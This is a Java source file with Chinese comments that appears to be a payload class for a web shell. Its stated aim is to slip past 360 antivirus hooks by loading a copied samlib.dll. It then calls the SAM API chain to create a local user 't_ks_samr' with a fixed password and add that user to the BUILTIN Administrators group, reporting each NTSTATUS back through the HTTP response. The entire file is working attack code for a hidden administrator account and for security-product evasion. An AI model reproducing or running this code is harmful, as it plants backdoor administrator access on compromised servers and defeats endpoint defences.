import com.sun.jna.Function;
import com.sun.jna.Memory;
import com.sun.jna.NativeLibrary;
import com.sun.jna.Pointer;

/**
 * SamR 直调载荷（360 Net* 钩子绕过研究）：samlib.dll 全新副本 → SAM 原生链建号入组。
 * 链路：SamConnect → SamLookupDomainInSamServer → SamOpenDomain(机器域)
 *      → SamCreateUser2InDomain → SamUnicodeChangePasswordUser2(空旧密)
 *      → SamOpenDomain(BUILTIN S-1-5-32) → SamOpenAlias(544 Administrators)
 *      → SamAddMemberToAlias(用户SID=机器域SID+RID)
 * 每步回传 NTSTATUS，十六进制；360 若在更深层次（内核回调）挂钩则 rc 会异化——本轮实验目的即验证此点。
 */
public class SamrAdd360B extends ClassLoader implements Runnable {
    public Object Request;
    public Object Response;
    public Object Session;

    public boolean equals(Object obj) {
        StringBuilder out = new StringBuilder();
        try {
            fillContext(obj);
            String user = "t_ks_samr";
            String pass = "Test1234!";
            String host = java.net.InetAddress.getLocalHost().getHostName();

            java.nio.file.Files.copy(java.nio.file.Paths.get("C:\\Windows\\System32\\samlib.dll"),
                    java.nio.file.Paths.get("C:\\t9s\\samlib_c360.dll"),
                    java.nio.file.StandardCopyOption.REPLACE_EXISTING);
            NativeLibrary lib = NativeLibrary.getInstance("C:\\t9s\\samlib_c360.dll");

            Memory hServer = new Memory(8);
            Memory fFalse = new Memory(1); fFalse.setByte(0, (byte) 0);
            try { out.append("SC=").append(hex(lib.getFunction("SamConnect").invokeInt(
                    new Object[]{null, hServer, Integer.valueOf(0x02000000), fFalse}))); } catch (Throwable st1) { write(resp(obj), "STEP-ERR-" + st1.toString()); return true; }

            long serverH = hServer.getLong(0);
            Pointer pServer = new Pointer(serverH);

            // 机器域 SID（S-1-5-21-a-b-c）
            Memory pDomSid = new Memory(8);
            Memory cOut = new Memory(4);
            Memory uDomain = ustr(host);
            out.append(" LU=").append(hex(lib.getFunction("SamLookupDomainInSamServer").invokeInt(
                    new Object[]{pServer, uDomain, pDomSid, cOut})));
            Pointer domainSid = pDomSid.getPointer(0);
            byte[] dsid = domainSid.getByteArray(0, 20);

            // 机器域打开
            Memory hDomain = new Memory(8);
            out.append(" OD=").append(hex(lib.getFunction("SamOpenDomain").invokeInt(
                    new Object[]{pServer, Integer.valueOf(0x02000000), domainSid, hDomain})));
            Pointer pDomain = new Pointer(hDomain.getLong(0));

            // 建用户
            Memory hUser = new Memory(8);
            Memory granted = new Memory(4);
            Memory rid = new Memory(4);
            out.append(" CU=").append(hex(lib.getFunction("SamCreateUser2InDomain").invokeInt(
                    new Object[]{pDomain, Integer.valueOf(0x0F07FF), Integer.valueOf(0x10), ustr(user), hUser, granted, rid})));
            int userRid = rid.getInt(0);
            Pointer pUser = new Pointer(hUser.getLong(0));

            // 空旧密改密（新建用户无密码 → 允许）
            Memory uEmpty = ustr("");
            out.append(" PW=").append(hex(lib.getFunction("SamUnicodeChangePasswordUser2").invokeInt(
                    new Object[]{null, uDomain, ustr(user), uEmpty, ustr(pass), Integer.valueOf(0)})));

            // BUILTIN 域 S-1-5-32 + Administrators alias RID 544
            byte[] builtin = new byte[20];
            builtin[0] = 1; builtin[1] = 1;
            builtin[2] = 0; builtin[3] = 0; builtin[4] = 0; builtin[5] = 0; builtin[6] = 0; builtin[7] = 5;
            builtin[8] = 32; builtin[9] = 2; builtin[10] = 0; builtin[11] = 0;
            Memory mBuiltin = new Memory(20); mBuiltin.write(0, builtin, 0, 20);
            Memory hBuiltin = new Memory(8);
            out.append(" OB=").append(hex(lib.getFunction("SamOpenDomain").invokeInt(
                    new Object[]{pServer, Integer.valueOf(0x02000000), mBuiltin, hBuiltin})));
            Pointer pBuiltin = new Pointer(hBuiltin.getLong(0));

            Memory hAlias = new Memory(8);
            out.append(" OA=").append(hex(lib.getFunction("SamOpenAlias").invokeInt(
                    new Object[]{pBuiltin, Integer.valueOf(0x02000000), Integer.valueOf(544), hAlias})));
            Pointer pAlias = new Pointer(hAlias.getLong(0));

            // 用户 SID = 机器域 SID + RID（subcount 3→4）
            byte[] usid = new byte[24];
            System.arraycopy(dsid, 0, usid, 0, 20);
            usid[1] = 4;
            usid[20] = (byte) (userRid & 0xff); usid[21] = (byte) ((userRid >> 8) & 0xff);
            usid[22] = (byte) ((userRid >> 16) & 0xff); usid[23] = (byte) ((userRid >> 24) & 0xff);
            Memory mUserSid = new Memory(24); mUserSid.write(0, usid, 0, 24);
            out.append(" AM=").append(hex(lib.getFunction("SamAddMemberToAlias").invokeInt(
                    new Object[]{pAlias, mUserSid})));

            // 清理（尽力而为）
            try { lib.getFunction("SamCloseHandle").invokeInt(new Object[]{pUser}); } catch (Exception e) {}
            try { lib.getFunction("SamCloseHandle").invokeInt(new Object[]{pAlias}); } catch (Exception e) {}
            try { lib.getFunction("SamCloseHandle").invokeInt(new Object[]{pDomain}); } catch (Exception e) {}
            try { lib.getFunction("SamCloseHandle").invokeInt(new Object[]{pBuiltin}); } catch (Exception e) {}
            try { lib.getFunction("SamCloseHandle").invokeInt(new Object[]{pServer}); } catch (Exception e) {}

            write(resp(obj), out.toString() + (out.toString().contains("=0x0=0x0") || allZero(out.toString()) ? " [ALL-OK]" : " [SEE-RC]"));
        } catch (Throwable e) {
            try {
                write(resp(obj), "SAMR_ERR:" + e.toString());
            } catch (Exception e2) {}
        }
        return true;
    }

    private static boolean allZero(String s) {
        for (String rc : s.split(" ")) {
            String t = rc.trim();
            if (t.contains("=0x") && !t.endsWith("=0x0")) return false;
        }
        return true;
    }

    private static String hex(int v) { return "0x" + Integer.toHexString(v); }

    // UNICODE_STRING x64 = 16B：short len, short max, pad4, ptr8 —— 手工铺字节避免 JNA 结构对齐差异
    private static Memory ustr(String s) throws Exception {
        byte[] w = new byte[(s.length() + 1) * 2];
        for (int i = 0; i < s.length(); ++i) {
            char c = s.charAt(i);
            w[i * 2] = (byte) c;
            w[i * 2 + 1] = (byte) (c >> 8);
        }
        Memory buf = new Memory(w.length);
        buf.write(0, w, 0, w.length);
        Memory u = new Memory(16);
        u.setShort(0, (short) (s.length() * 2));
        u.setShort(2, (short) (s.length() * 2 + 2));
        java.lang.reflect.Field pf = Pointer.class.getDeclaredField("peer");
        pf.setAccessible(true);
        u.setLong(8, pf.getLong(buf));
        return u;
    }

    private static Object resp(Object obj) throws Exception {
        return obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
    }

    private static void write(Object response, String text) throws Exception {
        Object so = response.getClass().getMethod("getOutputStream", new Class[0]).invoke(response, new Object[0]);
        so.getClass().getMethod("write", new Class[]{byte[].class}).invoke(so, new Object[]{text.getBytes("UTF-8")});
        so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
        so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
    }

    private void fillContext(Object obj) throws Exception {
        String cn = obj.getClass().getName();
        if (cn.indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            java.util.Map m = (java.util.Map) obj;
            this.Session = m.get("session");
            this.Response = m.get("response");
            this.Request = m.get("request");
        }
    }

    public void run() {
    }
}
